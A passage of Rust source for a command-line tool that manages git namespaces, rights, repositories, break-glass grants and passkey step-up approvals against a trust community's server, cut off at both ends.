    mut poll: P,
    deadline: Option<std::time::SystemTime>,
    now: impl Fn() -> std::time::SystemTime,
    mut sleep: S,
) -> CliResult<Value>
where
    P: FnMut() -> PF,
    PF: std::future::Future<Output = CliResult<Value>>,
    S: FnMut() -> SF,
    SF: std::future::Future<Output = ()>,
{
    loop {
        let v = poll().await?;
        if v.get("state").and_then(Value::as_str) != Some("pending") {
            return Ok(v);
        }
        // A deadline too far away to add the grace to never passes.
        if deadline
            .and_then(|d| d.checked_add(LINK_GRACE))
            .is_some_and(|d| now() > d)
        {
            return Ok(v);
        }
        sleep().await;
    }
}

/// [`follow`] against the VTC, every [`LINK_POLL`]. `link_id` is sent as the
/// VTC returned it; it is sanitised only where it is shown.
async fn follow_link(
    client: &VtcClient,
    key: &HolderKey,
    did: &str,
    link_id: &str,
    deadline: Option<std::time::SystemTime>,
) -> CliResult<Value> {
    follow(
        || async {
            Ok(serde_json::to_value(
                client
                    .git_ns_link_status(link_id, key)
                    .await
                    .map_err(|e| explain(e, did))?,
            )?)
        },
        deadline,
        affinidi_time::now,
        || tokio::time::sleep(LINK_POLL),
    )
    .await
}

/// Unpadded base64url, for the console link's fragment.
fn base64url(bytes: &[u8]) -> String {
    const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let b = [
            chunk[0],
            chunk.get(1).copied().unwrap_or(0),
            chunk.get(2).copied().unwrap_or(0),
        ];
        let n = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
        let chars = chunk.len() + 1;
        for i in 0..chars {
            out.push(A[((n >> (18 - 6 * i)) & 63) as usize] as char);
        }
    }
    out
}

/// A page of the admin console, on the VTC's origin.
///
/// `base` is the Trust-Task base the DID document advertises
/// (`https://vtc.example/v1`): the API mount, not the console. The console
/// is served beside the API on the same host at its own mount (`/admin`), so
/// a link built by appending to the API base lands on `/v1/admin/…`, which a
/// VTC serving a website answers with its home page. Keep the origin, drop
/// the path.
fn console_url(base: &str, page: &str) -> String {
    match url::Url::parse(base) {
        Ok(mut u) if u.has_host() => {
            u.set_path(&format!("/admin/{page}"));
            u.set_query(None);
            u.set_fragment(None);
            u.to_string()
        }
        _ => format!("{}/admin/{page}", base.trim_end_matches('/')),
    }
}

/// Where the admin console answers an operation-bound step-up: the console
/// is the WebAuthn relying party, so the passkey gesture happens there.
fn step_up_url(base: &str, request: &Value) -> String {
    let json = serde_json::to_vec(request).unwrap_or_default();
    format!(
        "{}#request={}",
        console_url(base, "step-up"),
        base64url(&json)
    )
}

/// Send a signed document; when it is refused for want of an operation-bound
/// passkey gesture (`details.stepUpRequest`), show where to make it, take the
/// answer, and send the **identical** document again.
///
/// The gesture is made in a browser, which is the WebAuthn relying party's
/// origin. A signed-in console answers it there, signed with its console key.
/// A member who is no console user answers with a step-up passkey: the page
/// cannot sign for them, so it shows an **answer code** — the passkey
/// assertion — and this profile's key signs the approve-response around it.
/// The passkey is in addition to that signature, never instead of it
/// (approve-response 0.5).
async fn send_with_step_up(
    client: &VtcClient,
    base: &str,
    type_uri: &str,
    doc: &str,
    did: &str,
    key: &HolderKey,
) -> CliResult<Value> {
    let mut type_uri = type_uri.to_string();
    let mut doc = doc.to_string();
    for _ in 0..4 {
        match client.git_ns_send_signed::<Value>(&type_uri, &doc).await {
            Ok(v) => return Ok(v),
            Err(e) => {
                // A community that does not serve this version yet is asked
                // at the one before it (trust-tasks-tf #1544), signed afresh:
                // the same payload, so the same operation and digest.
                if let Some(older) = vtc_client::git_ns::superseded_by(&type_uri)
                    && task_error(&e).is_some_and(|(code, _)| code == "unsupportedType")
                {
                    let sent: Value = serde_json::from_str(&doc)?;
                    doc = client.git_ns_sign(older, &sent["payload"], key).await?;
                    type_uri = older.to_string();
                    continue;
                }
                let Some(req) = vtc_client::git_ns::step_up_request(&e) else {
                    return Err(explain(e, did));
                };
                if let Some(note) = task_error(&e).and_then(|(_, m)| single_admin_step_up_note(&m))
                {
                    eprintln!("{note}");
                }
                ask_step_up(client, base, &req, key).await?;
            }
        }
    }
    Err("the step-up was not completed; nothing was changed".into())
}

/// Show where the passkey gesture `req` asks for is made, wait for the operator, and send the
/// answer code when the page gave one. Then the refused operation can be sent again.
pub(crate) async fn ask_step_up(
    client: &VtcClient,
    base: &str,
    req: &Value,
    key: &HolderKey,
) -> CliResult {
    let reason = terminal_safe(req["reason"].as_str().unwrap_or_default());
    let bound = terminal_safe(req["boundTo"].as_str().unwrap_or_default());
    vta_cli_common::tell_err!(
        "{BOLD}This needs a passkey gesture bound to this one request.{RESET}\n  \
         {reason}\n  bound to: {bound}",
        reason = shown(&reason)
    );
    eprintln!(
        "Open this in a browser and confirm with \
         your passkey — a console passkey, or the step-up passkey a community \
         administrator invited you to enrol (no sign-in needed):\n  {}\nPaste the \
         answer code the page shows and press Enter; if the page says the gesture \
         is recorded, just press Enter (within five minutes).",
        terminal_safe(&step_up_url(base, req))
    );
    let mut line = String::new();
    std::io::stdin().read_line(&mut line)?;
    let answer = line.trim();
    if !answer.is_empty() {
        answer_step_up(client, req, answer, key).await?;
    }
    Ok(())
}

/// What to say before the gesture, when the step-up stands in for a second
/// administrator under single-administrator mode (VTI-APV-022): the VTC's
/// refusal says so in its message.
fn single_admin_step_up_note(message: &str) -> Option<String> {
    message.contains("single-administrator mode").then(|| {
        format!(
            "{BOLD}Single-administrator mode:{RESET} this would record an elevated right for              you, which separation of duties normally leaves to another administrator. This              community runs as one administrator, so your passkey gesture stands in for another,              and the VTC audits it at Critical."
        )
    })
}

/// The note printed after a change the VTC accepted under single-administrator
/// mode's waiver of separation of duties (`ext.org.openvtc.selfGrantWaived`).
fn self_grant_waived_note(answer: &Value) -> Option<String> {
    let w = vtc_client::git_ns::self_grant_waived(answer)?;
    Some(format!(
        "{BOLD}Single-administrator waiver applied:{RESET} {} on {} was recorded for you on          your own passkey gesture, because nobody else in this community could grant it          (VTI-APV-022). The VTC wrote a Critical audit row, and the record stays marked as          self-granted under single-administrator mode.",
        terminal_safe(w["right"].as_str().unwrap_or("the right")),
        terminal_safe(w["resource"].as_str().unwrap_or("the resource")),
    ))
}

/// Sign `payload` as `type_uri` and send it through [`send_with_step_up`], so
/// a change the VTC answers with an operation-bound step-up — a self-grant
/// under single-administrator mode — is completed rather than refused, then
/// say when the single-administrator waiver applied.
pub(crate) async fn send_change<P: serde::Serialize>(
    client: &VtcClient,
    base: &str,
    type_uri: &str,
    payload: &P,
    did: &str,
    key: &HolderKey,
) -> CliResult<Value> {
    let doc = client.git_ns_sign(type_uri, payload, key).await?;
    let v = send_with_step_up(client, base, type_uri, &doc, did, key).await?;
    if let Some(note) = self_grant_waived_note(&v) {
        eprintln!("{note}");
    }
    Ok(v)
}

/// The prefix of the answer code `/admin/step-up` shows a member with no
/// console key: `sua1.<rawId>.<authenticatorData>.<clientDataJSON>.<signature>[.<userHandle>]`,
/// each part the browser's base64url. Dot-separated and unwrapped so it fits a
/// terminal line (macOS reads at most 1024 bytes a line from a tty).
const ANSWER_CODE_PREFIX: &str = "sua1.";

/// The `AuthenticatorAssertionResponse` an answer code carries.
fn assertion_from_answer_code(code: &str) -> CliResult<Value> {
    let rest = code.strip_prefix(ANSWER_CODE_PREFIX).ok_or(
        "that is not an answer code from the step-up page (it starts with `sua1.`); copy it again",
    )?;
    let parts: Vec<&str> = rest.split('.').collect();
    let b64url = |s: &str| {
        !s.is_empty()
            && s.bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
    };
    if !(4..=5).contains(&parts.len()) || !parts.iter().all(|p| b64url(p)) {
        return Err("that answer code is incomplete or damaged; copy all of it again".into());
    }
    let mut response = json!({
        "authenticatorData": parts[1],
        "clientDataJSON": parts[2],
        "signature": parts[3],
    });
    if let Some(handle) = parts.get(4) {
        response["userHandle"] = json!(handle);
    }
    Ok(json!({
        "id": parts[0],
        "rawId": parts[0],
        "type": "public-key",
        "response": response,
        "clientExtensionResults": {},
    }))
}

/// Answer `request` with the passkey assertion in `answer`, signed as this
/// profile (`auth/step-up/approve-response/0.7`).
async fn answer_step_up(
    client: &VtcClient,
    request: &Value,
    answer: &str,
    key: &HolderKey,
) -> CliResult {
    let subject = request["subject"].as_str().unwrap_or_default();
    if subject != key.holder_did() {
        return Err(format!(
            "this step-up was asked of {}, not of this profile ({})",
            terminal_safe(subject),
            key.holder_did()
        )
        .into());
    }
    let payload = json!({
        "subject": subject,
        "challenge": request["challenge"],
        "decision": "approved",
        "evidence": { "kind": "webauthn", "assertion": assertion_from_answer_code(answer)? },
    });
    let type_uri = vtc_client::git_ns::STEP_UP_APPROVE_RESPONSE_TYPE;
    let doc = client.git_ns_sign(type_uri, &payload, key).await?;
    let ack: Value = client
        .git_ns_send_signed(type_uri, &doc)
        .await
        .map_err(|e| explain(e, key.holder_did()))?;
    match ack["status"].as_str() {
        Some("recorded") => Ok(()),
        _ => Err(format!(
            "the community did not record the gesture: {}",
            terminal_safe(ack["reason"].as_str().unwrap_or("no reason given"))
        )
        .into()),
    }
}

/// The token of a step-up passkey invite: the link an administrator sent
/// (`…/admin/enrol-step-up#token=…`), or the token alone.
fn invite_token(invite: &str) -> CliResult<String> {
    let invite = invite.trim();
    let token = match invite.split_once("#token=") {
        Some((_, t)) => t.split('&').next().unwrap_or_default(),
        None => invite,
    };
    let ok = (16..=512).contains(&token.len())
        && token
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_');
    if !ok {
        return Err(
            "that is not a step-up passkey invite: paste the whole link the administrator sent"
                .into(),
        );
    }
    Ok(token.to_string())
}

/// Where the browser finishes a redemption `redeem/start` opened: the start's
/// response, in the fragment, which a browser never sends to a server.
fn enrol_url(base: &str, started: &Value) -> String {
    let json = serde_json::to_vec(started).unwrap_or_default();
    format!(
        "{}#enrollment={}",
        console_url(base, "enrol-step-up"),
        base64url(&json)
    )
}

/// A break-glass record's flag, for a listing line.
fn break_glass_flag(record: &Value) -> String {
    let Some(bg) = record.get("breakGlass").filter(|v| v.is_object()) else {
        return String::new();
    };
    match bg.get("ratifiedBy").and_then(Value::as_str) {
        Some(by) => format!("  [break-glass, ratified by {}]", terminal_safe(by)),
        None => format!(
            "  {BOLD}[BREAK-GLASS, UNRATIFIED since {}]{RESET}",
            terminal_safe(bg["recordedAt"].as_str().unwrap_or_default())
        ),
    }
}

/// The break-glass records of a `git-ns/view/0.7` answer asked for with
/// `breakGlass: true`, each with its `namespace` and its `state` —
/// `unratified`, `pending` (not yet in effect) or `ratified` — unratified and
/// pending first, newest first within each.
fn break_glass_items(view: &Value, now: std::time::SystemTime) -> Vec<Value> {
    let namespace_of = |resource: &str| {
        let ns_resource: String = resource
            .splitn(3, '/')
            .take(2)
            .collect::<Vec<_>>()
            .join("/");
        view["namespaces"]
            .as_array()
            .into_iter()
            .flatten()
            .find(|n| {
                format!(
                    "{}/{}",
                    n["forge"].as_str().unwrap_or_default(),
                    n["owner"].as_str().unwrap_or_default()
                ) == ns_resource
            })
            .and_then(|n| n["id"].as_str())
            .map(str::to_string)
    };
    let mut items: Vec<Value> = view["rights"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|r| r.get("breakGlass").is_some_and(Value::is_object))
        .map(|r| {
            let bg = &r["breakGlass"];
            let pending = bg["effectiveAt"]
                .as_str()
                .and_then(|t| affinidi_time::parse_rfc3339(t).ok())
                .is_some_and(|t| t > now);
            let state = if bg.get("ratifiedBy").is_some_and(|v| !v.is_null()) {
                "ratified"
            } else if pending {
                "pending"
            } else {
                "unratified"
            };
            let mut it = r.clone();
            it["state"] = state.into();
            if let Some(ns) = namespace_of(r["resource"].as_str().unwrap_or_default()) {
                it["namespace"] = ns.into();
            }
            it
        })
        .collect();
    items.sort_by(|a, b| {
        (a["state"] == "ratified")
            .cmp(&(b["state"] == "ratified"))
            .then_with(|| {
                b.pointer("/breakGlass/recordedAt")
                    .and_then(Value::as_str)
                    .cmp(&a.pointer("/breakGlass/recordedAt").and_then(Value::as_str))
            })
    });
    items
}

/// The ratify command for one unratified break-glass record, quoted so it
/// pastes as it stands in sh, bash, zsh and fish.
fn ratify_command(record: &Value) -> String {
    format!(
        "{} git ratify --subject={} --right={} --resource={} --break-glass-at={}",
        shell_word(bin_name()),
        shell_word(record["subject"].as_str().unwrap_or_default()),
        shell_word(record["right"].as_str().unwrap_or_default()),
        shell_word(record["resource"].as_str().unwrap_or_default()),
        shell_word(
            record
                .pointer("/breakGlass/recordedAt")
                .and_then(Value::as_str)
                .unwrap_or_default()
        ),
    )
}

/// Run one `cnm git` command.
///
/// Every signed command is a `git-ns/*` Trust Task, and they all go the one
/// way, through the connect helper `cnm backup` shares ([`vtc_target::connect_for_tasks`]):
/// over TSP when the VTC advertises it, else DIDComm, else a signed document
/// over HTTPS — `transport` (`--transport`) pins one. The session is closed on
/// every path out.
///
/// Reads included: the administrator's listings are signed `git-ns/*` reads
/// too, answered from this DID's standing rather than an admin session.
pub async fn run(
    command: GitCommands,
    keyring_key: &str,
    target: &VtcTarget,
    transport: TransportChoice,
) -> CliResult {
    let vtc = vtc_target::connect_for_tasks(keyring_key, target, transport).await?;
    let outcome = run_task(command, &vtc.client, keyring_key, target).await;
    vtc.client.shutdown().await;
    outcome
}

/// A signed command, over `client` — whichever transport it was built for.
async fn run_task(
    command: GitCommands,
    client: &VtcClient,
    keyring_key: &str,
    target: &VtcTarget,
) -> CliResult {
    match command {
        GitCommands::Namespace { command } => match command {
            NamespaceCommands::Bind { forge, owner, mode } => {
                let (did, key) = signing_key(keyring_key)?;
                let mode = match mode {
                    ModeArg::Bridge => "bridge",
                    ModeArg::Manual => "manual",
                };
                let (forge, owner) = (forge.to_lowercase(), owner.to_lowercase());
                let resp = announce_then(
                    &mut std::io::stderr(),
                    &bind_notice(&forge, &owner),
                    client.git_ns_bind(&forge, &owner, mode, &key),
                )
                .await
                .map_err(|e| explain(e, &did))?;
                let v = serde_json::to_value(&resp)?;
                if is_json_output() {
                    return Ok(print_json(&v)?);
                }
                println!(
                    "{BOLD}{}/{}{RESET} — {} ({})",
                    shown(v["namespace"]["forge"].as_str().unwrap_or_default()),
                    shown(v["namespace"]["owner"].as_str().unwrap_or_default()),
                    shown(v["namespace"]["state"].as_str().unwrap_or_default()),
                    shown(v["namespace"]["id"].as_str().unwrap_or_default())
                );
                if let Some(url) = v.pointer("/next/url").and_then(Value::as_str) {
                    println!(
                        "Prove control of the owner on the forge to finish binding:\n  {url}",
                        url = shown(url)
                    );
                }
                Ok(())
            }
            NamespaceCommands::Unbind { namespace } => {
                let (did, key) = signing_key(keyring_key)?;
                let resp = client
                    .git_ns_unbind(&namespace, &key)
                    .await
                    .map_err(|e| explain(e, &did))?;
                show(&resp)
            }
            NamespaceCommands::List => {
                let (did, key) = signing_key(keyring_key)?;
                let v = client
                    .git_ns_namespace_list(None, &key)
                    .await
                    .map_err(|e| explain(e, &did))?;
                if is_json_output() {
                    return Ok(print_json(&v)?);
                }
                let namespaces = v["namespaces"].as_array().cloned().unwrap_or_default();
                if namespaces.is_empty() {
                    println!("No namespaces.");
                }
                for ns in &namespaces {
                    println!(
                        "{BOLD}{}{RESET}  {}  {} {}  admins: {}  repos: {}{}",
                        terminal_safe(ns["resource"].as_str().unwrap_or_default()),
                        terminal_safe(ns["id"].as_str().unwrap_or_default()),
                        shown(ns["mode"].as_str().unwrap_or_default()),
                        shown(ns["state"].as_str().unwrap_or_default()),
                        ns["admins"].as_array().map_or(0, Vec::len),
                        ns["repoCount"],
                        if ns["headless"] == true {
                            "  [HEADLESS: no admin]"
                        } else {
                            ""
                        }
                    );
                }
                Ok(())
            }
        },
        GitCommands::Grant {
            subject,
            right,
            resource,
            expires_in,
            reason,
        } => {
            let subject = did_arg("--subject", &subject)?;
            let (did, key) = signing_key(keyring_key)?;
            let mut payload = json!({
                "subject": subject,
                "right": right.as_str(),
                "resource": resource.to_lowercase(),
            });
            if let Some(d) = expires_in {
                let secs = parse_duration_secs(&d)?;
                let at = affinidi_time::now()
                    .checked_add(std::time::Duration::from_secs(secs))
                    .and_then(|at| vta_sdk::tt_time::rfc3339_secs(at).ok())
                    .ok_or_else(|| format!("--expires {d} is too far away"))?;
                payload["expiresAt"] = json!(at);
            }
            if let Some(r) = reason {
                payload["reason"] = json!(r);
            }
            let payload: specs::right::grant::v0_5::Payload = serde_json::from_value(payload)
                .map_err(|e| format!("that grant is not well formed: {e}"))?;
            let v = send_change(
                client,
                &target.base,
                vtc_client::git_ns::GIT_NS_GRANT_TYPE,
                &payload,
                &did,
                &key,
            )
            .await?;
            show(&v)
        }
        GitCommands::Revoke {
            subject,
            right,
            resource,
            reason,
        } => {
            let subject = did_arg("--subject", &subject)?;
            let (did, key) = signing_key(keyring_key)?;
            let mut payload = json!({
                "subject": subject,
                "right": right.as_str(),
                "resource": resource.to_lowercase(),
            });
            if let Some(r) = reason {
                payload["reason"] = json!(r);
            }
            let payload: specs::right::revoke::v0_5::Payload = serde_json::from_value(payload)
                .map_err(|e| format!("that revocation is not well formed: {e}"))?;
            let resp = client
                .git_ns_revoke(&payload, &key)
                .await
                .map_err(|e| explain(e, &did))?;
            show(&resp)
        }
        GitCommands::Create {
            namespace,
            name,
            visibility,
            description,
            owners,
        } => {
            for o in &owners {
                did_arg("--owner", o)?;
            }
            let (did, key) = signing_key(keyring_key)?;
            let mut payload = json!({
                "namespace": namespace,
                "name": name.to_lowercase(),
                "visibility": match visibility {
                    VisibilityArg::Public => "public",
                    VisibilityArg::Private => "private",
                },
            });
            if let Some(d) = description {
                payload["description"] = json!(d);
            }
            if !owners.is_empty() {
                payload["owners"] = json!(owners);
            }
            let payload: specs::repo::create::v0_5::Payload = serde_json::from_value(payload)
                .map_err(|e| format!("that repository is not well formed: {e}"))?;
            let v = send_change(
                client,
                &target.base,
                vtc_client::git_ns::GIT_NS_REPO_CREATE_TYPE,
                &payload,
                &did,
                &key,
            )
            .await?;
            if is_json_output() {
                return Ok(print_json(&v)?);
            }
            println!(
                "{BOLD}{}{RESET} — {}",
                shown(v["repo"]["resource"].as_str().unwrap_or_default()),
                shown(v["repo"]["state"].as_str().unwrap_or_default())
            );
            for (i, step) in v["manualSteps"]
                .as_array()
                .into_iter()
                .flatten()
                .enumerate()
            {
                println!("  {}. {}", i + 1, shown(step.as_str().unwrap_or_default()));
            }
            Ok(())
        }
        GitCommands::Transfer { resource, to } => {
            let to = did_arg("--to", &to)?;
            let (did, key) = signing_key(keyring_key)?;
            let resp = client
                .git_ns_transfer(&resource.to_lowercase(), &to, &key)
                .await
                .map_err(|e| explain(e, &did))?;
            show(&resp)
        }
        GitCommands::Archive { resource } => {
            let (did, key) = signing_key(keyring_key)?;
            let resp = client
                .git_ns_archive(&resource.to_lowercase(), &key)
                .await
                .map_err(|e| explain(e, &did))?;
            show(&resp)
        }
        GitCommands::Repos { namespace } => {
            let (did, key) = signing_key(keyring_key)?;
            let v = client
                .git_ns_repo_list(namespace.as_deref(), &key)
                .await
                .map_err(|e| explain(e, &did))?;
            if is_json_output() {
                return Ok(print_json(&v)?);
            }
            let repos = v["repos"].as_array().cloned().unwrap_or_default();
            if repos.is_empty() {
                println!("No repositories.");
            }
            for r in &repos {
                println!(
                    "{BOLD}{}{RESET}  {}  owners: {}  sync: {}",
                    terminal_safe(r["resource"].as_str().unwrap_or_default()),
                    shown(r["state"].as_str().unwrap_or_default()),
                    r["owners"].as_array().map_or(0, Vec::len),
                    shown(r["syncState"].as_str().unwrap_or_default())
                );
            }
            Ok(())
        }
        GitCommands::BreakGlassList { resource } => {
            let (did, key) = signing_key(keyring_key)?;
            let resp = client
                .git_ns_view(
                    resource.map(|r| r.to_lowercase()).as_deref(),
                    true,
                    true,
                    &key,
                )
                .await
                .map_err(|e| explain(e, &did))?;
            let v = serde_json::to_value(&resp)?;
            let items = break_glass_items(&v, affinidi_time::now());
            if is_json_output() {
                return Ok(print_json(&json!({ "items": items }))?);
            }
            if items.is_empty() {
                println!("No break-glass records.");
            }
            for it in &items {
                println!(
                    "{BOLD}{}{RESET}  {}  {}  {} — {}",
                    terminal_safe(it["state"].as_str().unwrap_or_default()),
                    terminal_safe(it["resource"].as_str().unwrap_or_default()),
                    terminal_safe(it["right"].as_str().unwrap_or_default()),
                    terminal_safe(it["subject"].as_str().unwrap_or_default()),
                    terminal_safe(
                        it.pointer("/breakGlass/justification")
                            .and_then(Value::as_str)
                            .unwrap_or_default()
                    ),
                );
                if it["state"] != "ratified" {
                    println!("    ratify: {}", ratify_command(it));
                    println!(
                        "    revoke: {} git revoke --subject {} --right {} --resource {}",
                        shell_word(bin_name()),
                        shell_word(it["subject"].as_str().unwrap_or_default()),
                        shell_word(it["right"].as_str().unwrap_or_default()),
                        shell_word(it["resource"].as_str().unwrap_or_default()),
                    );
                }
            }
            Ok(())
        }
        GitCommands::Adopt { resource, owners } => {
            for o in &owners {
                did_arg("--owner", o)?;
            }
            let (did, key) = signing_key(keyring_key)?;
            let payload = json!({ "resource": resource.to_lowercase(), "owners": owners });
            let v = send_change(
                client,
                &target.base,
                vtc_client::git_ns::GIT_NS_REPO_ADOPT_TYPE,
                &payload,
                &did,
                &key,
            )
            .await?;
            show(&v)
        }
        GitCommands::View { resource, admin } => {
            let (did, key) = signing_key(keyring_key)?;
            let resp = client
                .git_ns_view(resource.as_deref(), admin, false, &key)
                .await
                .map_err(|e| explain(e, &did))?;
            let v = serde_json::to_value(&resp)?;
            if is_json_output() {
                return Ok(print_json(&v)?);
            }
            let rights = v["rights"].as_array().cloned().unwrap_or_default();
            let unratified: Vec<&Value> = rights
                .iter()
                .filter(|r| {
                    r.get("breakGlass")
                        .is_some_and(|b| b.get("ratifiedBy").is_none())
                        && r["subject"].as_str() != Some(did.as_str())
                })
                .collect();
            if !unratified.is_empty() {
                println!(
                    "{BOLD}{} break-glass grant(s) await ratification or revocation:{RESET}",
                    unratified.len()
                );
                for r in &unratified {
                    println!(
                        "  {} holds {} on {} — {}\n    ratify: {}",
                        terminal_safe(r["subject"].as_str().unwrap_or_default()),
                        terminal_safe(r["right"].as_str().unwrap_or_default()),
                        terminal_safe(r["resource"].as_str().unwrap_or_default()),
                        terminal_safe(
                            r.pointer("/breakGlass/justification")
                                .and_then(Value::as_str)
                                .unwrap_or_default()
                        ),
                        ratify_command(r),
                    );
                }
                println!();
            }
            for ns in v["namespaces"].as_array().into_iter().flatten() {
                println!(
                    "{BOLD}{}/{}{RESET}  {}  {} {}",
                    terminal_safe(ns["forge"].as_str().unwrap_or_default()),
                    terminal_safe(ns["owner"].as_str().unwrap_or_default()),
                    terminal_safe(ns["id"].as_str().unwrap_or_default()),
                    shown(ns["mode"].as_str().unwrap_or_default()),
                    shown(ns["state"].as_str().unwrap_or_default())
                );
            }
            for r in &rights {
                println!(
                    "  {}  {}  {}{}",
                    terminal_safe(r["resource"].as_str().unwrap_or_default()),
                    terminal_safe(r["right"].as_str().unwrap_or_default()),
                    terminal_safe(r["subject"].as_str().unwrap_or_default()),
                    break_glass_flag(r),
                );
            }
            for a in v["accounts"].as_array().into_iter().flatten() {
                println!(
                    "  linked: {} {} ({})",
                    terminal_safe(
                        a.pointer("/account/forge")
                            .and_then(Value::as_str)
                            .unwrap_or_default()
                    ),
                    terminal_safe(
                        a.pointer("/account/login")
                            .and_then(Value::as_str)
                            .unwrap_or_default()
                    ),
                    terminal_safe(
                        a.pointer("/account/id")
                            .and_then(Value::as_str)
                            .unwrap_or_default()
                    ),
                );
            }
            Ok(())
        }
        GitCommands::EnrolStepUpPasskey { invite } => {
            let (did, key) = signing_key(keyring_key)?;
            let token = invite_token(&invite)?;
            let code = dialoguer::Password::new()
                .with_prompt("Claim code (the administrator sent it separately)")
                .interact()?;
            let type_uri = vtc_client::git_ns::STEP_UP_PASSKEY_REDEEM_START_TYPE;
            let payload = json!({ "token": token, "claimCode": code.trim() });
            let doc = client.git_ns_sign(type_uri, &payload, &key).await?;
            let started: Value = client
                .git_ns_send_signed(type_uri, &doc)
                .await
                .map_err(|e| explain(e, &did))?;
            if started["subject"].as_str() != Some(did.as_str()) {
                return Err(
                    "the community answered for a different DID; nothing was enrolled".into(),
                );
            }
            eprintln!(
                "{BOLD}Open this in a browser to create the passkey{RESET} (within five \
                 minutes; the link is for you alone — do not share it):\n  {}\n{DIM}It will \
                 answer only the step-ups this community asks of {did}, and always beside a \
                 document you sign here.{RESET}",
                enrol_url(&target.base, &started),
                did = shown(&did)
            );
            Ok(())
        }
        GitCommands::BreakGlass {
            resource,
            right,
            justification,
        } => {
            if !matches!(
                right,
                RightArg::NsAdmin | RightArg::RepoCreate | RightArg::RepoOwn
            ) {
                return Err(format!(
                    "{} is not elevated: grant it to yourself with `{} git grant`",
                    right.as_str(),
                    shell_word(bin_name())
                )
                .into());
            }
            if justification.trim().is_empty() {
                return Err("a break-glass needs a justification".into());
            }
            let (did, key) = signing_key(keyring_key)?;
            let payload = json!({
                "right": right.as_str(),
                "resource": resource.to_lowercase(),
                "justification": justification,
            });
            let payload: specs::right::break_glass::v0_3::Payload = serde_json::from_value(payload)
                .map_err(|e| format!("that break-glass is not well formed: {e}"))?;
            let type_uri = vtc_client::git_ns::GIT_NS_BREAK_GLASS_TYPE;
            let doc = client.git_ns_sign(type_uri, &payload, &key).await?;
            eprintln!(
                "{DIM}Every community administrator and every admin of this namespace will be \
                     told, with your justification, and the grant stays flagged until one of \
                     them ratifies or revokes it.{RESET}"
            );
            let v = send_with_step_up(client, &target.base, type_uri, &doc, &did, &key).await?;
            show(&v)
        }
        GitCommands::Ratify {
            resource,
            subject,
            right,
            break_glass_at,
            statement,
        } => {
            let subject = did_arg("--subject", &subject)?;
            let (did, key) = signing_key(keyring_key)?;
            let mut payload = json!({
                "subject": subject,
                "right": right.as_str(),
                "resource": resource.to_lowercase(),
                "breakGlassAt": break_glass_at,
            });
            if let Some(s) = statement {
                payload["statement"] = json!(s);
            }
            let payload: specs::right::ratify::v0_3::Payload = serde_json::from_value(payload)
                .map_err(|e| format!("that ratification is not well formed: {e}"))?;
            let resp = client
                .git_ns_ratify(&payload, &key)
                .await
                .map_err(|e| explain(e, &did))?;
            show(&resp)
        }
        GitCommands::Link {
            forge,
            list,
            status,
            no_wait,
        } => {
            let (did, key) = signing_key(keyring_key)?;
            let json_mode = is_json_output();
            if list {
                let resp = client
                    .git_ns_view(None, false, false, &key)
                    .await
                    .map_err(|e| explain(e, &did))?;
                let accounts = serde_json::to_value(&resp)?["accounts"].take();
                if json_mode {
                    return Ok(print_json(&json!({ "accounts": accounts }))?);
                }
                let lines = account_lines(&accounts);
                if lines.is_empty() {
                    println!(
                        "No forge account is linked to {}. Link one:\n  {} git link --forge <forge>",
                        terminal_safe(&did),
                        shell_word(bin_name())
                    );
                }
                for line in lines {
                    println!("{line}");
                }
                return Ok(());
            }
            let (link_id, deadline) = match (status, forge) {
                (Some(id), _) => (id, None),
                (None, Some(forge)) => {
                    let forge = forge.to_lowercase();
                    let v = serde_json::to_value(
                        client
                            .git_ns_link_account(&forge, &key)
                            .await
                            .map_err(|e| explain(e, &did))?,
                    )?;
                    // Refuse a URL this client will not show before anything
                    // is printed, JSON included.
                    let text = link_instructions(&forge, &v)?;
                    if no_wait && json_mode {
                        return Ok(print_json(&v)?);
                    }
                    // With JSON output, stdout carries only the final answer.
                    if json_mode {
                        eprintln!("{text}");
                    } else {
                        println!("{text}");
                    }
                    if no_wait {
                        return Ok(());
                    }
                    let deadline = v
                        .get("expiresAt")
                        .and_then(Value::as_str)
                        .and_then(|t| affinidi_time::parse_rfc3339(t).ok());
                    let link_id = v
                        .get("linkId")
                        .and_then(Value::as_str)
                        .unwrap_or_default()
                        .to_string();
                    (link_id, deadline)
                }
                (None, None) => return Err("name the forge to link: --forge <host>".into()),
            };
            let v = if no_wait {
                serde_json::to_value(
                    client
                        .git_ns_link_status(&link_id, &key)
                        .await
                        .map_err(|e| explain(e, &did))?,
                )?
            } else {
                eprintln!(
                    "{DIM}Waiting for the forge to confirm (Ctrl-C stops waiting; the link \
                     continues){RESET}"
                );
                follow_link(client, &key, &did, &link_id, deadline).await?
            };
            finish_link(&mut std::io::stdout(), json_mode, &v, &did, &link_id)
        }
        GitCommands::Unlink { forge, account_id } => {
            let (did, key) = signing_key(keyring_key)?;
            let forge = forge.to_lowercase();
            // Name the account being unlinked: the one linked now, unless the
            // operator named it. Either way the request carries the guard.
            let account_id =
                match account_id {
                    Some(id) => id,
                    None => {
                        // `git view` answers current members only; a member whose
                        // access lapsed may still unlink, naming the account.
                        let resp = client.git_ns_view(None, false, false, &key).await.map_err(|e| {
                        format!(
                            "{}\nIf you are no longer a current member you can still unlink, \
                             naming the account:\n  {} git unlink --forge {} --account-id <id>",
                            explain(e, &did),
                            shell_word(bin_name()),
                            shell_word(&terminal_safe(&forge))
                        )
                    })?;
                        let accounts = serde_json::to_value(&resp)?["accounts"].take();
                        linked_account_id(&accounts, &forge).ok_or_else(|| {
                            format!(
                                "no account is linked to {} on {}. See what is linked:\n  {} git \
                             link --list",
                                terminal_safe(&did),
                                terminal_safe(&forge),
                                shell_word(bin_name())
                            )
                        })?
                    }
                };
            let v = serde_json::to_value(
                client
                    .git_ns_unlink_account(&forge, Some(&account_id), &key)
                    .await
                    .map_err(|e| explain(e, &did))?,
            )?;
            if is_json_output() {
                return Ok(print_json(&v)?);
            }
            println!("{}", unlink_line(&v, &did));
            Ok(())
        }
        GitCommands::Drift {
            command:
                DriftCommands::Resolve {
                    resource,
                    action,
                    kind,
                    account_id,
                    account_login,
                    observed,
                    subject,
                    reason,
                },
        } => {
            let subject = subject
